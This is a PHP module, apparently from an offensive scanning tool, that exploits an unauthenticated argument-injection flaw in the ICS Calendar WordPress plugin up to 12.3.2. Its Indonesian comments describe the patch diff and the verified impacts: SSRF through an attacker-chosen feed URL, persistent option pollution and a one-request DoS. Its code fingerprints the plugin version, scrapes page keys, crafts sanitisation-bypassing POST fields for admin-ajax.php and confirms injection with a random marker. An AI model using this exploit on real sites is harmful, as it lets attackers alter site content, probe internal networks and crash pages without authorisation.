<?php
/**
 * bbhx — mod-icscalendar
 * modul unauth: ICS Calendar <= 12.3.2 (fixed 12.4.0, rilis 2026-12-31; CVE publik: belum ada)
 *
 * Temuan dari patch-diff 12.3.2 vs 12.4.0 (r34ics-ajax.php + class-r34ics.php):
 *   1) wp_ajax_nopriv_r34ics_ajax: $args = array_merge($args, $js_args); loop sanitasi
 *      `if (!in_array($key, array_keys($valid_atts))) { continue; }` -> key asing (mis. `args`)
 *      TETAP ada di $args (12.4.0: key invalid di-unset, args wajib ctype_xdigit, limit panjang/node, is_scalar).
 *   2) display_calendar(): $args = array_merge(defaults, $args); extract($args); -> key `args`
 *      menimpa variabel lokal $args dengan array mentah attacker. Semua yang membaca $args setelah extract
 *      (display_calendar_ics_data_init, display_calendar_date_range, template, print_button_html) memakai
 *      nilai attacker tanpa wp_kses_post / stripslashes / konversi uniqid URL (12.4.0: validasi ulang + buang key invalid).
 *   3) _ajax_container_attributes(): `print` truthy + `ajax_key` hex -> update_option('r34ics_ajax_args_'.<hex>, $args)
 *      -> opsi ber-prefix bisa diisi array attacker; kalau key = data-args halaman (hex, tampil di HTML)
 *      -> args kalender halaman itu ketimpa (persisten selama belum ada render shortcode / page cache).
 *
 * Dampak (terverifikasi lab 12.3.2, bukan RCE):
 *   - render kalender dengan args bebas via POST nopriv: title/view/url/... (mis. `url` = feed ICS eksternal
 *     arbitrary -> wp_http_validate_url tetap jalan jadi SSRF publik, konten event dari feed attacker tampil di halaman target);
 *   - option pollution `r34ics_ajax_args_<hex>` + `r34ics_feed_urls` (URL attacker tersimpan);
 *   - DoS 1 request: `limitdays` string -> TypeError PHP 8 di display_calendar_date_range().
 */

/** true kalau versi < 12.4.0 (rentan); null kalau versi gak diketahui */
function ics_ver_vuln($version) {
    if ($version === null || $version === '') return null;
    $v = preg_replace('/[^0-9.].*$/', '', (string) $version);
    if ($v === '' || $v === null) return null;
    return version_compare($v, '12.4.0', '<');
}

/** key args valid: hex 8..64 char (ajax_args_get pakai ctype_xdigit; data-args = md5 32 hex) */
function ics_valid_key($key) {
    return is_string($key) && preg_match('/^[0-9a-f]{8,64}$/i', $key) === 1;
}

/** ambil kandidat data-args key dari HTML halaman (container AJAX ICS Calendar) */
function ics_extract_keys($html) {
    $keys = [];
    $html = (string) $html;
    if (preg_match_all('/class=["\'][^"\']*r34ics-ajax-container[^"\']*["\'][^>]*data-args=["\']([0-9a-fA-F]{8,64})["\']/i', $html, $m)) {
        foreach ($m[1] as $k) $keys[strtolower($k)] = true;
    }
    if (preg_match_all('/data-args=["\']([0-9a-fA-F]{8,64})["\'][^>]*class=["\'][^"\']*r34ics-ajax-container/i', $html, $m2)) {
        foreach ($m2[1] as $k) $keys[strtolower($k)] = true;
    }
    if (!$keys && preg_match_all('/data-args=["\']([0-9a-fA-F]{32})["\']/i', $html, $m3)) {
        foreach ($m3[1] as $k) $keys[strtolower($k)] = true;
    }
    return array_keys($keys);
}

/** field POST r34ics_ajax: js_args[args][<k>] = nested args mentah (bypass sanitasi) */
function ics_ajax_fields($key, array $inject) {
    $fields = [
        'action'     => 'r34ics_ajax',
        'args'       => $key,
        'subaction'  => 'display_calendar',
    ];
    foreach ($inject as $k => $v) $fields['js_args[args][' . $k . ']'] = $v;
    return $fields;
}

/** POST ke admin-ajax.php (unauth, nonce nggak ada di 12.3.2) */
function ics_ajax(Http $h, $key, array $inject, &$detail = null) {
    $r = $h->request($h->u('/wp-admin/admin-ajax.php'), ics_ajax_fields($key, $inject));
    $detail = 'code ' . $r['code'] . ' len ' . strlen((string) $r['body']) . (!empty($r['error']) ? ' err ' . $r['error'] : '');
    return $r;
}

/** inject args lalu cek marker muncul di judul kalender (`ics-calendar-title`) */
function ics_inject_check(Http $h, $key, array $inject, $marker, &$detail = null) {
    $r = ics_ajax($h, $key, $inject, $detail);
    $body = (string) $r['body'];
    $hit = $marker !== '' && strpos($body, (string) $marker) !== false && has($body, 'ics-calendar-title');
    if ($hit) {
        $pos = strpos($body, (string) $marker);
        $snip = substr(preg_replace('/\s+/', ' ', $body), max(0, $pos - 70), 180);
        $detail .= ' | ' . trim($snip);
    }
    return $hit;
}

/** versi plugin: readme.txt Stable tag (fallback header file utama kalau server nge-serve source .php) */
function ics_version(Http $h) {
    $r = $h->request($h->u('/wp-content/plugins/ics-calendar/readme.txt'));
    if ($r['code'] === 200 && !preg_match('/<html/i', substr((string) $r['body'], 0, 300))
        && preg_match('/^\s*Stable tag:\s*([0-9][^\r\n]*)/mi', (string) $r['body'], $m)) {
        return trim($m[1]);
    }
    $f = $h->request($h->u('/wp-content/plugins/ics-calendar/ics-calendar.php'));
    if ($f['code'] === 200 && preg_match('/^\s*\*?\s*Version:\s*([0-9][0-9.]*)/mi', (string) $f['body'], $m)) {
        return $m[1];
    }
    return null;
}

/** penanda judul default */
function ics_marker() {
    return 'BBHX-ICS-' . strtoupper(bin2hex(random_bytes(3)));
}
